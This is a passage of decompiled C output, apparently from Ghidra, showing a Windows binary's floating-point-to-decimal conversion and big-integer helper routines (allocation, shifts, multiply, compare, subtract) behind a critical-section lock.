            goto LAB_1400064ab;
          }
          if ((int)uVar6 < 1) {
            uVar8 = 0x10;
            if (*(int *)((longlong)puVar10 + 0x14) < 2) {
              uVar8 = (uint)(*(int *)(puVar10 + 3) != 0) << 4;
            }
          }
          else {
            uVar8 = 0x20;
            bVar18 = (char)iVar7 + 0x31;
          }
          *pbVar28 = bVar18;
          pbVar37 = pbVar28 + 1;
          goto LAB_140005b50;
        }
      }
      else {
        FUN_1400068b0(puVar17);
        uVar33 = 1;
      }
      if (((int)uVar6 < 0) || ((uVar6 == 0 && param_5 == 0 && ((*param_3 & 1) == 0)))) {
        if (local_80 == 0) {
          if (0 < (int)uVar33) goto LAB_14000625d;
        }
        else {
          if ((1 < *(int *)((longlong)puVar10 + 0x14)) || (*(int *)(puVar10 + 3) != 0)) {
            if (local_80 == 2) goto LAB_1400062b8;
            while( true ) {
              pbVar37 = pbVar28 + 1;
              uVar6 = FUN_140006ed0((longlong)puVar16,(longlong)puVar14);
              if ((int)uVar6 < 1) break;
              *pbVar28 = (byte)uVar35;
              puVar17 = FUN_140006920(puVar14,10,0);
              if (puVar15 == puVar14) {
                puVar15 = puVar17;
              }
              puVar10 = FUN_140006920(puVar10,10,0);
              iVar7 = FUN_140004d80((longlong)puVar10,(longlong)puVar16);
              uVar35 = iVar7 + 0x30;
              puVar14 = puVar17;
              pbVar28 = pbVar37;
            }
            if (uVar35 == 0x39) {
LAB_1400064ab:
              *pbVar28 = 0x39;
              pbVar28 = pbVar37;
              goto LAB_140005f19;
            }
            uVar35 = uVar35 + 1;
            local_80 = 0x20;
LAB_140006145:
            *pbVar28 = (byte)uVar35;
            uVar8 = local_80;
            goto LAB_140005b50;
          }
          if ((int)uVar33 < 1) {
            pbVar37 = pbVar28 + 1;
            local_80 = uVar8;
            goto LAB_140006145;
          }
LAB_14000625d:
          puVar10 = (undefined8 *)FUN_140006da0(puVar10,1);
          uVar6 = FUN_140006ed0((longlong)puVar10,(longlong)puVar16);
          if (((int)uVar6 < 1) && ((uVar6 != 0 || ((uVar35 & 1) == 0)))) {
            local_80 = 0x20;
            goto LAB_1400062ae;
          }
          if (uVar35 == 0x39) {
            pbVar37 = pbVar28 + 1;
            goto LAB_1400064ab;
          }
          local_80 = 0x20;
          uVar35 = iVar7 + 0x31;
        }
LAB_1400062ae:
        if (*(int *)((longlong)puVar10 + 0x14) < 2) {
          if (*(int *)(puVar10 + 3) == 0) {
            pbVar37 = pbVar28 + 1;
          }
          else {
            local_80 = 0x10;
            pbVar37 = pbVar28 + 1;
          }
        }
        else {
LAB_1400062b8:
          pbVar37 = pbVar28 + 1;
          local_80 = 0x10;
        }
        goto LAB_140006145;
      }
      pbVar37 = pbVar28 + 1;
      if ((0 < (int)uVar33) && (local_80 != 2)) {
        if (uVar35 == 0x39) goto LAB_1400064ab;
        *pbVar28 = (char)iVar7 + 0x31;
        uVar8 = 0x20;
        goto LAB_140005b50;
      }
      *pbVar28 = bVar18;
      if (local_4c[0] != local_d8) goto code_r0x000140005a4f;
      goto LAB_140005c66;
    }
LAB_140005c10:
    local_4c[0] = 1;
    pbVar28 = local_a8;
    while( true ) {
      pbVar37 = pbVar28 + 1;
      iVar7 = FUN_140004d80((longlong)puVar10,(longlong)puVar16);
      uVar35 = iVar7 + 0x30;
      *pbVar28 = (byte)uVar35;
      if ((int)local_d8 <= (int)local_4c[0]) break;
      puVar10 = FUN_140006920(puVar10,10,0);
      local_4c[0] = local_4c[0] + 1;
      pbVar28 = pbVar37;
    }
    puVar15 = (undefined8 *)0x0;
LAB_140005c66:
    if (local_80 == 0) {
      puVar10 = (undefined8 *)FUN_140006da0(puVar10,1);
      uVar6 = FUN_140006ed0((longlong)puVar10,(longlong)puVar16);
      if (((int)uVar6 < 1) && ((uVar6 != 0 || ((uVar35 & 1) == 0)))) goto LAB_14000605a;
LAB_140005f06:
      pbVar28 = pbVar37;
LAB_140005f19:
      do {
        pbVar37 = pbVar28;
        pbVar28 = pbVar37 + -1;
        if (pbVar37[-1] != 0x39) {
          *pbVar28 = pbVar37[-1] + 1;
          uVar8 = 0x20;
          goto LAB_140005b50;
        }
      } while (pbVar28 != local_a8);
      local_7c = local_7c + 1;
      *local_a8 = 0x31;
      uVar8 = 0x20;
    }
    else {
      if (local_80 == 2) {
LAB_14000605a:
        uVar8 = 0x10;
        pbVar28 = pbVar37;
        if (*(int *)((longlong)puVar10 + 0x14) < 2) {
          iVar7 = *(int *)(puVar10 + 3);
          goto LAB_140005c91;
        }
      }
      else {
        if ((1 < *(int *)((longlong)puVar10 + 0x14)) || (iVar7 = 0, *(int *)(puVar10 + 3) != 0))
        goto LAB_140005f06;
LAB_140005c91:
        uVar8 = (uint)(iVar7 != 0) << 4;
        pbVar28 = pbVar37;
      }
      do {
        pbVar37 = pbVar28;
        pbVar28 = pbVar37 + -1;
      } while (pbVar37[-1] == 0x30);
    }
LAB_140005b50:
    FUN_1400068b0(puVar16);
    pbVar29 = local_a8;
    local_a8 = pbVar37;
    if (puVar14 == (undefined8 *)0x0) goto LAB_1400056d6;
    if ((puVar15 != (undefined8 *)0x0) && (puVar15 != puVar14)) {
      FUN_1400068b0(puVar15);
    }
  }
  else {
    param_5 = 0;
    bVar2 = iVar30 + 0x3fdU < 0x7f8;
LAB_140005540:
    local_4c[0] = (int)((double)iVar7 * _DAT_1400095b8) + 3;
    local_a8 = (byte *)FUN_140004c90(local_4c[0]);
    local_80 = param_1[3] - 1;
    if (local_80 != 0) {
      local_7c = 0;
      bVar5 = true;
      local_d8 = 0xffffffff;
      uVar1 = 0xffffffff;
LAB_14000536f:
      uVar31 = 2;
      if (-1 < (int)local_80) {
        uVar31 = local_80;
      }
      local_80 = uVar31;
      if ((uVar35 & 8) != 0) {
        local_80 = 3 - uVar31;
        goto LAB_140005394;
      }
      goto LAB_140005760;
    }
    local_7c = 0;
    if (iVar19 < 0) {
      local_d8 = 0xffffffff;
      uVar1 = 0xffffffff;
      goto LAB_140005776;
    }
    bVar5 = true;
    local_d8 = 0xffffffff;
    uVar1 = 0xffffffff;
LAB_140005650:
    if (param_1[5] < (int)uVar33) goto LAB_14000576b;
    dVar41 = *(double *)(PTR_DAT_140009890 + (longlong)(int)uVar33 * 8);
    if ((-1 < (int)local_7c) || (0 < (int)uVar1)) {
LAB_140005e2c:
      local_4c[0] = 1;
      uVar35 = (uint)(dVar38 / dVar41);
      *local_a8 = (char)uVar35 + 0x30;
      dVar40 = DAT_1400095c8;
      local_7c = uVar33 + 1;
      dVar38 = dVar38 - (double)(int)uVar35 * dVar41;
      pbVar28 = local_a8;
      while( true ) {
        pbVar37 = pbVar28 + 1;
        pbVar29 = local_a8;
        if (dVar38 == 0.0) break;
        if (local_4c[0] == uVar1) {
          uVar31 = uVar33;
          if (local_80 != 0) {
            if (local_80 == 1) {
              uVar22 = (uint)*pbVar28;
              goto LAB_1400054f8;
            }
            uVar8 = 0x10;
            local_a8 = pbVar37;
            goto LAB_1400056d6;
          }
          uVar22 = (uint)*pbVar28;
          if ((dVar41 < dVar38 + dVar38) || ((dVar38 + dVar38 == dVar41 && ((uVar35 & 1) != 0))))
          goto LAB_1400054f8;
          uVar8 = 0x10;
          goto LAB_140006330;
        }
        local_4c[0] = local_4c[0] + 1;
        uVar35 = (uint)((dVar38 * dVar40) / dVar41);
        *pbVar37 = (char)uVar35 + 0x30;
        dVar38 = dVar38 * dVar40 - (double)(int)uVar35 * dVar41;
        pbVar28 = pbVar37;
      }
      local_a8 = pbVar37;
      goto LAB_1400056d6;
    }
    if ((uVar1 != 0) || (dVar38 <= dVar41 * _DAT_1400095e0)) goto LAB_14000596b;
    local_7c = uVar33 + 2;
    puVar16 = (undefined8 *)0x0;
    puVar14 = (undefined8 *)0x0;
LAB_1400056b2:
    *local_a8 = 0x31;
    uVar8 = 0x20;
    pbVar29 = local_a8;
    local_a8 = local_a8 + 1;
LAB_1400056c1:
    FUN_1400068b0(puVar16);
    if (puVar14 == (undefined8 *)0x0) goto LAB_1400056d6;
  }
  FUN_1400068b0(puVar14);
LAB_1400056d6:
  FUN_1400068b0(puVar10);
  *local_a8 = 0;
  *param_7 = local_7c;
  if (param_8 != (undefined8 *)0x0) {
    *param_8 = local_a8;
  }
  *param_4 = *param_4 | uVar8;
  return (int *)pbVar29;
}




void FUN_140006520(longlong param_1,uint param_2)

{
  uint *puVar1;
  sbyte sVar2;
  int iVar3;
  uint *puVar4;
  longlong lVar5;
  uint *puVar6;
  uint *puVar7;
  uint *puVar8;
  uint uVar9;
  longlong lVar10;
  
  lVar5 = (longlong)*(int *)(param_1 + 0x14);
  if ((int)param_2 >> 5 < *(int *)(param_1 + 0x14)) {
    puVar1 = (uint *)(param_1 + 0x18);
    lVar10 = (longlong)((int)param_2 >> 5);
    puVar4 = puVar1 + lVar5;
    puVar7 = puVar1 + lVar10;
    if ((param_2 & 0x1f) == 0) {
      puVar6 = puVar1;
      if (puVar4 <= puVar7) goto LAB_14000653f;
      do {
        puVar8 = puVar7 + 1;
        *puVar6 = *puVar7;
        puVar7 = puVar8;
        puVar6 = puVar6 + 1;
      } while (puVar8 < puVar4);
      puVar4 = puVar1 + (lVar5 - lVar10);
    }
    else {
      sVar2 = (sbyte)(param_2 & 0x1f);
      uVar9 = *puVar7 >> sVar2;
      if (puVar7 + 1 < puVar4) {
        puVar6 = puVar1;
        puVar7 = puVar7 + 1;
        do {
          puVar8 = puVar7 + 1;
          *puVar6 = *puVar7 << (0x20U - sVar2 & 0x1f) | uVar9;
          uVar9 = *puVar7 >> sVar2;
          puVar6 = puVar6 + 1;
          puVar7 = puVar8;
        } while (puVar8 < puVar4);
        puVar4 = (uint *)(param_1 + 0x14 + (lVar5 - lVar10) * 4);
        *puVar4 = uVar9;
        if (uVar9 == 0) goto LAB_1400065f6;
      }
      else {
        *(uint *)(param_1 + 0x18) = uVar9;
        if (uVar9 == 0) goto LAB_14000653f;
        puVar4 = puVar1;
      }
      puVar4 = puVar4 + 1;
    }
LAB_1400065f6:
    iVar3 = (int)((longlong)puVar4 - (longlong)puVar1 >> 2);
    *(int *)(param_1 + 0x14) = iVar3;
    if (iVar3 != 0) {
      return;
    }
  }
  else {
LAB_14000653f:
    *(undefined4 *)(param_1 + 0x14) = 0;
  }
  *(undefined4 *)(param_1 + 0x18) = 0;
  return;
}




int FUN_140006630(longlong param_1)

{
  uint *puVar1;
  uint uVar2;
  int iVar3;
  uint *puVar4;
  int iVar5;
  
  puVar4 = (uint *)(param_1 + 0x18);
  puVar1 = puVar4 + *(int *)(param_1 + 0x14);
  iVar5 = 0;
  while( true ) {
    if (puVar1 <= puVar4) {
      return iVar5;
    }
    if (*puVar4 != 0) break;
    puVar4 = puVar4 + 1;
    iVar5 = iVar5 + 0x20;
  }
  if (puVar1 <= puVar4) {
    return iVar5;
  }
  iVar3 = 0;
  for (uVar2 = *puVar4; (uVar2 & 1) == 0; uVar2 = uVar2 >> 1 | 0x80000000) {
    iVar3 = iVar3 + 1;
  }
  return iVar5 + iVar3;
}




/* WARNING: Removing unreachable block (ram,0x000140006743) */
/* WARNING: Removing unreachable block (ram,0x000140006728) */
/* WARNING: Removing unreachable block (ram,0x000140006734) */

void FUN_140006670(int param_1)

{
  if (DAT_14000caf0 != 2) {
    if (DAT_14000caf0 != 0) {
      if (DAT_14000caf0 == 1) {
        do {
          Sleep(1);
        } while (DAT_14000caf0 == 1);
        if (DAT_14000caf0 == 2) goto LAB_140006706;
      }
      return;
    }
    LOCK();
    DAT_14000caf0 = 1;
    UNLOCK();
    InitializeCriticalSection((LPCRITICAL_SECTION)&DAT_14000cb00);
    InitializeCriticalSection((LPCRITICAL_SECTION)&DAT_14000cb28);
    FUN_140001440(FUN_140006760);
    DAT_14000caf0 = 2;
  }
LAB_140006706:
                    /* WARNING: Could not recover jumptable at 0x00014000671a. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  EnterCriticalSection((LPCRITICAL_SECTION)(&DAT_14000cb00 + (-param_1 & 0x28)));
  return;
}




void FUN_140006760(void)

{
  int iVar1;
  
  iVar1 = DAT_14000caf0;
  LOCK();
  DAT_14000caf0 = 3;
  UNLOCK();
  if (iVar1 == 2) {
    DeleteCriticalSection((LPCRITICAL_SECTION)&DAT_14000cb00);
                    /* WARNING: Could not recover jumptable at 0x0001400067a8. Too many branches */
                    /* WARNING: Treating indirect jump as call */
    DeleteCriticalSection((LPCRITICAL_SECTION)&DAT_14000cb28);
    return;
  }
  return;
}




void FUN_1400067b0(int param_1)

{
  int iVar1;
  undefined8 *puVar2;
  ulonglong uVar3;
  int iVar4;
  
  FUN_140006670(0);
  iVar1 = DAT_14000caf0;
  if (param_1 < 10) {
    puVar2 = *(undefined8 **)(&DAT_14000caa0 + (longlong)param_1 * 8);
    if (puVar2 != (undefined8 *)0x0) {
      *(undefined8 *)(&DAT_14000caa0 + (longlong)param_1 * 8) = *puVar2;
      goto joined_r0x00014000683f;
    }
    iVar4 = 1 << ((byte)param_1 & 0x1f);
    uVar3 = (longlong)(iVar4 + -1) * 4 + 0x27U >> 3;
    if (0x120 < ((longlong)(PTR_DAT_140008060 + -0x14000c1a0) >> 3) + uVar3) goto LAB_140006824;
    puVar2 = (undefined8 *)PTR_DAT_140008060;
    PTR_DAT_140008060 = PTR_DAT_140008060 + uVar3 * 8;
  }
  else {
    iVar4 = 1 << ((byte)param_1 & 0x1f);
    uVar3 = (longlong)(iVar4 + -1) * 4 + 0x27U >> 3 & 0xffffffff;
LAB_140006824:
    puVar2 = malloc(uVar3 << 3);
    if (puVar2 == (undefined8 *)0x0) {
      return;
    }
  }
  iVar1 = DAT_14000caf0;
  *(int *)(puVar2 + 1) = param_1;
  *(int *)((longlong)puVar2 + 0xc) = iVar4;
joined_r0x00014000683f:
  if (iVar1 == 2) {
    LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_14000cb00);
  }
  puVar2[2] = 0;
  return;
}




void FUN_1400068b0(undefined8 *param_1)

{
  undefined8 uVar1;
  bool bVar2;
  
  if (param_1 != (undefined8 *)0x0) {
    if (9 < *(int *)(param_1 + 1)) {
      free(param_1);
      return;
    }
    FUN_140006670(0);
    bVar2 = DAT_14000caf0 == 2;
    uVar1 = *(undefined8 *)(&DAT_14000caa0 + (longlong)*(int *)(param_1 + 1) * 8);
    *(undefined8 **)(&DAT_14000caa0 + (longlong)*(int *)(param_1 + 1) * 8) = param_1;
    *param_1 = uVar1;
    if (bVar2) {
                    /* WARNING: Could not recover jumptable at 0x000140006915. Too many branches */
                    /* WARNING: Treating indirect jump as call */
      LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_14000cb00);
      return;
    }
  }
  return;
}




undefined8 * FUN_140006920(undefined8 *param_1,int param_2,int param_3)

{
  int iVar1;
  ulonglong uVar2;
  undefined8 *puVar3;
  longlong lVar4;
  undefined4 uVar5;
  ulonglong uVar6;
  
  iVar1 = *(int *)((longlong)param_1 + 0x14);
  uVar6 = (ulonglong)param_3;
  lVar4 = 0;
  do {
    uVar2 = (ulonglong)*(uint *)((longlong)param_1 + lVar4 * 4 + 0x18) * (longlong)param_2 + uVar6;
    *(int *)((longlong)param_1 + lVar4 * 4 + 0x18) = (int)uVar2;
    lVar4 = lVar4 + 1;
    uVar6 = uVar2 >> 0x20;
  } while ((int)lVar4 < iVar1);
  puVar3 = param_1;
  if (uVar6 != 0) {
    uVar5 = (undefined4)(uVar2 >> 0x20);
    if (iVar1 < *(int *)((longlong)param_1 + 0xc)) {
      *(undefined4 *)((longlong)param_1 + (longlong)iVar1 * 4 + 0x18) = uVar5;
      *(int *)((longlong)param_1 + 0x14) = iVar1 + 1;
    }
    else {
      puVar3 = (undefined8 *)FUN_1400067b0(*(int *)(param_1 + 1) + 1);
      if (puVar3 != (undefined8 *)0x0) {
        memcpy(puVar3 + 2,param_1 + 2,(longlong)*(int *)((longlong)param_1 + 0x14) * 4 + 8);
        FUN_1400068b0(param_1);
        *(undefined4 *)((longlong)puVar3 + (longlong)iVar1 * 4 + 0x18) = uVar5;
        *(int *)((longlong)puVar3 + 0x14) = iVar1 + 1;
      }
    }
  }
  return puVar3;
}




void FUN_1400069e0(undefined4 param_1)

{
  int iVar1;
  undefined8 uVar2;
  undefined8 *puVar3;
  
  FUN_140006670(0);
  if (DAT_14000caa8 == (undefined8 *)0x0) {
    if (((longlong)(PTR_DAT_140008060 + -0x14000c1a0) >> 3) + 5U < 0x121) {
      puVar3 = (undefined8 *)PTR_DAT_140008060;
      PTR_DAT_140008060 = PTR_DAT_140008060 + 0x28;
    }
    else {
      puVar3 = malloc(0x28);
      if (puVar3 == (undefined8 *)0x0) {
        return;
      }
    }
    iVar1 = DAT_14000caf0;
    puVar3[1] = DAT_140009768;
  }
  else {
    puVar3 = DAT_14000caa8;
    DAT_14000caa8 = (undefined8 *)*DAT_14000caa8;
    iVar1 = DAT_14000caf0;
  }
  if (iVar1 == 2) {
    LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_14000cb00);
  }
  uVar2 = DAT_140009770;
  *(undefined4 *)(puVar3 + 3) = param_1;
  puVar3[2] = uVar2;
  return;
}




longlong FUN_140006aa0(longlong param_1,longlong param_2)

{
  uint *puVar1;
  uint *puVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  uint uVar6;
  longlong lVar7;
  ulonglong uVar8;
  int iVar9;
  uint *puVar10;
  uint *puVar11;
  int iVar12;
  uint *puVar13;
  ulonglong uVar14;
  longlong lVar15;
  uint *puVar16;
  uint *puVar17;
  
  iVar3 = *(int *)(param_1 + 0x14);
  iVar9 = *(int *)(param_2 + 0x14);
  lVar15 = param_1;
  iVar4 = iVar9;
  if (iVar9 <= iVar3) {
    lVar15 = param_2;
    param_2 = param_1;
    iVar4 = iVar3;
    iVar3 = iVar9;
  }
  iVar9 = *(int *)(param_2 + 8);
  iVar12 = iVar4 + iVar3;
  if (*(int *)(param_2 + 0xc) < iVar12) {
    iVar9 = iVar9 + 1;
  }
  lVar7 = FUN_1400067b0(iVar9);
  if (lVar7 != 0) {
    puVar17 = (uint *)(lVar7 + 0x18);
    puVar13 = puVar17 + iVar12;
    if (puVar17 < puVar13) {
      memset(puVar17,0,((longlong)puVar13 + (-0x19 - lVar7) & 0xfffffffffffffffcU) + 4);
    }
    puVar16 = (uint *)(lVar15 + 0x18);
    puVar1 = puVar16 + iVar3;
    puVar2 = (uint *)(param_2 + 0x18) + iVar4;
    if (puVar16 < puVar1) {
      lVar15 = 4;
      if ((uint *)(param_2 + 0x19U) <= puVar2) {
        lVar15 = ((longlong)puVar2 + (-0x19 - param_2) & 0xfffffffffffffffcU) + 4;
      }
      do {
        while( true ) {
          uVar5 = *puVar16;
          puVar16 = puVar16 + 1;
          if (uVar5 == 0) break;
          uVar14 = 0;
          puVar10 = puVar17;
          puVar11 = (uint *)(param_2 + 0x18);
          do {
            uVar6 = *puVar11;
            puVar11 = puVar11 + 1;
            uVar8 = (ulonglong)uVar6 * (ulonglong)uVar5 + (ulonglong)*puVar10 + uVar14;
            *puVar10 = (uint)uVar8;
            uVar14 = uVar8 >> 0x20;
            puVar10 = puVar10 + 1;
          } while (puVar11 < puVar2);
          *(int *)((longlong)puVar17 + lVar15) = (int)(uVar8 >> 0x20);
          puVar17 = puVar17 + 1;
          if (puVar1 <= puVar16) goto LAB_140006bd8;
        }
        puVar17 = puVar17 + 1;
      } while (puVar16 < puVar1);
    }
LAB_140006bd8:
    if (0 < iVar12) {
      do {
        puVar17 = puVar13 + -1;
        puVar13 = puVar13 + -1;
        if (*puVar17 != 0) break;
        iVar12 = iVar12 + -1;
      } while (iVar12 != 0);
    }
    *(int *)(lVar7 + 0x14) = iVar12;
  }
  return lVar7;
}




undefined8 * FUN_140006c10(undefined8 *param_1,uint param_2)

{
  uint uVar1;
  undefined8 *puVar2;
  undefined8 *puVar3;
  uint uVar4;
  
  if (((param_2 & 3) == 0) ||
     (param_1 = FUN_140006920(param_1,*(int *)(&DAT_140009620 +
                                              (longlong)(int)((param_2 & 3) - 1) * 4),0),
     param_1 != (undefined8 *)0x0)) {
    uVar4 = (int)param_2 >> 2;
    if (uVar4 == 0) {
      return param_1;
    }
    puVar3 = DAT_14000c180;
    if (DAT_14000c180 == (undefined8 *)0x0) {
      FUN_140006670(1);
      puVar3 = DAT_14000c180;
      if (DAT_14000c180 == (undefined8 *)0x0) {
        puVar3 = (undefined8 *)FUN_1400067b0(1);
        if (puVar3 == (undefined8 *)0x0) {
          DAT_14000c180 = (undefined8 *)0x0;
          goto LAB_140006d18;
        }
        DAT_14000c180 = puVar3;
        *(undefined8 *)((longlong)puVar3 + 0x14) = 0x27100000001;
        *puVar3 = 0;
      }
      if (DAT_14000caf0 == 2) {
        LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_14000cb28);
      }
    }
    while( true ) {
      uVar1 = uVar4 & 1;
      uVar4 = (int)uVar4 >> 1;
      if (uVar1 != 0) {
        puVar2 = (undefined8 *)FUN_140006aa0((longlong)param_1,(longlong)puVar3);
        if (puVar2 == (undefined8 *)0x0) goto LAB_140006d18;
        FUN_1400068b0(param_1);
        param_1 = puVar2;
      }
      if (uVar4 == 0) break;
      puVar2 = (undefined8 *)*puVar3;
      if (puVar2 == (undefined8 *)0x0) {
        FUN_140006670(1);
        puVar2 = (undefined8 *)*puVar3;
        if (puVar2 == (undefined8 *)0x0) {
          puVar2 = (undefined8 *)FUN_140006aa0((longlong)puVar3,(longlong)puVar3);
          *puVar3 = puVar2;
          if (puVar2 == (undefined8 *)0x0) goto LAB_140006d18;
          *puVar2 = 0;
        }
        if (DAT_14000caf0 == 2) {
          LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_14000cb28);
        }
      }
      puVar3 = puVar2;
    }
  }
  else {
LAB_140006d18:
    param_1 = (undefined8 *)0x0;
  }
  return param_1;
}




longlong FUN_140006da0(undefined8 *param_1,uint param_2)

{
  uint *puVar1;
  int iVar2;
  sbyte sVar3;
  longlong lVar4;
  longlong lVar5;
  int iVar6;
  int iVar7;
  uint uVar8;
  uint *puVar9;
  uint *puVar10;
  uint *puVar11;
  uint *puVar12;
  int iVar13;
  
  iVar6 = *(int *)(param_1 + 1);
  uVar8 = (int)param_2 >> 5;
  iVar7 = *(int *)((longlong)param_1 + 0x14) + uVar8;
  iVar13 = iVar7 + 1;
  for (iVar2 = *(int *)((longlong)param_1 + 0xc); iVar2 < iVar13; iVar2 = iVar2 * 2) {
    iVar6 = iVar6 + 1;
  }
  lVar4 = FUN_1400067b0(iVar6);
  if (lVar4 == 0) {
    return 0;
  }
  puVar10 = (uint *)(lVar4 + 0x18);
  puVar11 = puVar10;
  if (0 < (int)uVar8) {
    puVar11 = puVar10 + uVar8;
    memset(puVar10,0,(ulonglong)uVar8 * 4);
  }
  puVar10 = (uint *)(param_1 + 3);
  puVar1 = puVar10 + *(int *)((longlong)param_1 + 0x14);
  if ((param_2 & 0x1f) == 0) {
    do {
      puVar9 = puVar11 + 1;
      puVar12 = puVar10 + 1;
      *puVar11 = *puVar10;
      if (puVar1 <= puVar12) break;
      puVar11 = puVar11 + 2;
      puVar10 = puVar10 + 2;
      *puVar9 = *puVar12;
    } while (puVar10 < puVar1);
  }
  else {
    uVar8 = 0;
    sVar3 = (sbyte)(param_2 & 0x1f);
    puVar12 = puVar11;
    do {
      puVar9 = puVar10 + 1;
      *puVar12 = *puVar10 << sVar3 | uVar8;
      uVar8 = *puVar10 >> (0x20U - sVar3 & 0x1f);
      puVar10 = puVar9;
      puVar12 = puVar12 + 1;
    } while (puVar9 < puVar1);
    lVar5 = ((longlong)puVar1 + (-0x19 - (longlong)param_1) & 0xfffffffffffffffcU) + 4;
    if (puVar1 < (uint *)((longlong)param_1 + 0x19U)) {
      lVar5 = 4;
    }
    *(uint *)((longlong)puVar11 + lVar5) = uVar8;
    if (uVar8 != 0) goto LAB_140006e92;
  }
  iVar13 = iVar7;
LAB_140006e92:
  *(int *)(lVar4 + 0x14) = iVar13;
  FUN_1400068b0(param_1);
  return lVar4;
}




uint FUN_140006ed0(longlong param_1,longlong param_2)

{
  int iVar1;
  uint *puVar2;
  uint *puVar3;
  uint uVar4;
  
  iVar1 = *(int *)(param_2 + 0x14);
  uVar4 = *(int *)(param_1 + 0x14) - iVar1;
  if (uVar4 == 0) {
    puVar2 = (uint *)(param_1 + 0x18) + iVar1;
    puVar3 = (uint *)(param_2 + 0x18 + (longlong)iVar1 * 4);
    do {
      puVar2 = puVar2 + -1;
      puVar3 = puVar3 + -1;
      if (*puVar2 != *puVar3) {
        return -(uint)(*puVar2 < *puVar3) | 1;
      }
    } while ((uint *)(param_1 + 0x18) < puVar2);
  }
  return uVar4;
}




longlong FUN_140006f20(longlong param_1,longlong param_2)

{
  int *piVar1;
  uint uVar2;
  int iVar3;
  uint *puVar4;
  longlong lVar5;
  ulonglong uVar6;
  longlong lVar7;
  longlong lVar8;
  longlong lVar9;
  uint *puVar10;
  ulonglong uVar11;
  int *piVar12;
  undefined4 uVar13;
  uint uVar14;
  uint *puVar15;
  ulonglong uVar16;
  bool bVar17;
  
  iVar3 = *(int *)(param_2 + 0x14);
  lVar8 = param_1;
  if (*(int *)(param_1 + 0x14) == iVar3) {
    puVar4 = (uint *)(param_1 + 0x18U) + iVar3;
    puVar10 = (uint *)(param_2 + 0x18 + (longlong)iVar3 * 4);
    do {
      puVar4 = puVar4 + -1;
      puVar10 = puVar10 + -1;
      if (*puVar4 != *puVar10) {
        uVar13 = 1;
        if (*puVar10 <= *puVar4) goto LAB_140006f7e;
        goto LAB_140006f89;
      }
    } while ((uint *)(param_1 + 0x18U) < puVar4);
    lVar5 = FUN_1400067b0(0);
    if (lVar5 != 0) {
      *(undefined8 *)(lVar5 + 0x14) = 1;
    }
  }
  else {
    uVar13 = 1;
    if (-1 < *(int *)(param_1 + 0x14) - iVar3) {
LAB_140006f7e:
      uVar13 = 0;
      lVar8 = param_2;
      param_2 = param_1;
    }
LAB_140006f89:
    lVar5 = FUN_1400067b0(*(int *)(param_2 + 8));
    if (lVar5 != 0) {
      *(undefined4 *)(lVar5 + 0x10) = uVar13;
      uVar14 = *(uint *)(param_2 + 0x14);
      uVar6 = (ulonglong)(int)uVar14;
      lVar9 = 0x18;
      uVar11 = 0;
      puVar4 = (uint *)(param_2 + 0x18 + uVar6 * 4);
      uVar16 = lVar8 + 0x18 + (longlong)*(int *)(lVar8 + 0x14) * 4;
      do {
        lVar7 = ((ulonglong)*(uint *)(param_2 + lVar9) - (ulonglong)*(uint *)(lVar8 + lVar9)) -
                uVar11;
        iVar3 = (int)lVar7;
        *(int *)(lVar5 + lVar9) = iVar3;
        lVar9 = lVar9 + 4;
        uVar11 = (ulonglong)((uint)((ulonglong)lVar7 >> 0x20) & 1);
      } while ((ulonglong)(lVar9 + lVar8) < uVar16);
      bVar17 = uVar16 < lVar8 + 0x19U;
      uVar16 = (uVar16 - lVar8) - 0x19 >> 2;
      lVar8 = uVar16 * 4 + 4;
      if (bVar17) {
        lVar8 = 4;
      }
      puVar15 = (uint *)(param_2 + 0x18 + lVar8);
      piVar1 = (int *)(lVar5 + 0x18 + lVar8);
      puVar10 = puVar15;
      piVar12 = piVar1;
      if (puVar15 < puVar4) {
        do {
          uVar2 = *puVar10;
          puVar10 = puVar10 + 1;
          iVar3 = (int)(uVar2 - uVar11);
          *piVar12 = iVar3;
          uVar11 = (ulonglong)((uint)(uVar2 - uVar11 >> 0x20) & 1);
          piVar12 = piVar12 + 1;
        } while (puVar10 < puVar4);
        lVar8 = (longlong)piVar1 +
                ((longlong)puVar4 + (-1 - (longlong)puVar15) & 0xfffffffffffffffcU);
      }
      else {
        lVar8 = uVar16 << 2;
        if (bVar17) {
          lVar8 = 0;
        }
        lVar8 = lVar5 + 0x18 + lVar8;
      }
      while (iVar3 == 0) {
        piVar1 = (int *)(lVar8 + -4);
        lVar8 = lVar8 + -4;
        uVar14 = (int)uVar6 - 1;
        uVar6 = (ulonglong)uVar14;
        iVar3 = *piVar1;
      }
      *(uint *)(lVar5 + 0x14) = uVar14;
    }
  }
  return lVar5;
}




ulonglong FUN_1400070f0(longlong param_1,int *param_2)

{
  ulonglong uVar1;
  longlong lVar2;
  uint uVar3;
  byte bVar4;
  uint uVar5;
  ulonglong uVar6;
  uint uVar7;
  
  uVar1 = param_1 + 0x18;
  lVar2 = uVar1 + (longlong)*(int *)(param_1 + 0x14) * 4;
  uVar3 = *(uint *)(lVar2 + -4);
  uVar7 = 0x1f;
  if (uVar3 != 0) {
    for (; uVar3 >> uVar7 == 0; uVar7 = uVar7 - 1) {
    }
  }
  uVar7 = uVar7 ^ 0x1f;
  *param_2 = 0x20 - uVar7;
  if ((int)uVar7 < 0xb) {
    uVar5 = 0;
    bVar4 = 0xb - (char)uVar7;
    if (uVar1 < lVar2 - 4U) {
      uVar5 = *(uint *)(lVar2 + -8) >> (bVar4 & 0x1f);
    }
    return CONCAT44(uVar3 >> (bVar4 & 0x1f),uVar3 << ((char)uVar7 + 0x15U & 0x1f) | uVar5) |
           0x3ff0000000000000;
  }
  bVar4 = (byte)(uVar7 - 0xb);
  if (uVar1 < lVar2 - 4U) {
    uVar5 = *(uint *)(lVar2 + -8);
    uVar6 = (ulonglong)uVar5;
    if (uVar7 - 0xb != 0) {
      uVar3 = uVar3 << (bVar4 & 0x1f) | uVar5 >> (0x20 - bVar4 & 0x1f);
      uVar5 = uVar5 << (bVar4 & 0x1f);
      uVar6 = (ulonglong)uVar5;
      if (uVar1 < lVar2 - 8U) {
        return CONCAT44(uVar3,uVar5 | *(uint *)(lVar2 + -0xc) >> (0x20 - bVar4 & 0x1f)) |
               0x3ff0000000000000;
      }
    }
  }
  else {
    uVar6 = 0;
    if (uVar7 != 0xb) {
